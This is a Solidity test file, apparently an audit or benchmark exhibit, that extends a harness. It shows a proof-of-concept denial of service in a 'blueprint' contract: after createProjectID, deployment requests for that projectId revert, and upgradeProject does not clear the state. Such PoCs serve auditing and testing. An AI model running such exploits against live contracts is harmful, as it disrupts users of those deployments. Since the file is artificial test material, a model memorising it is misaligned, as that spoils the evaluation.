// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_110_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address creator = address(0xC0FFEE);
        _attacker(creator);
        _victim(creator);
        _protocol(address(blueprint));

        // Before: deployment request for a fresh projectId succeeds
        bytes32 freshPid = keccak256("fresh_before");
        vm.prank(creator);
        bool okBefore = _probe(
            "deployReq",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                freshPid,
                "proposal",
                "url"
            )
        );
        assertTrue(okBefore, "before probe should succeed");

        // Creator creates project via createProjectID
        vm.prank(creator);
        bytes32 pid = blueprint.createProjectID();

        // After: deployment request for that projectId reverts
        vm.prank(creator);
        bool okAfter = _probe(
            "deployReq",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "proposal",
                "url"
            )
        );
        assertFalse(okAfter, "after probe should revert (DoS)");

        // Recovery: upgradeProject does not clear the created flag
        vm.prank(creator);
        blueprint.upgradeProject(pid);
        vm.prank(creator);
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");

        // Recovery: a fresh projectId works
        bytes32 pid2 = keccak256("fresh_after");
        vm.prank(creator);
        blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal", "url");
    }
}
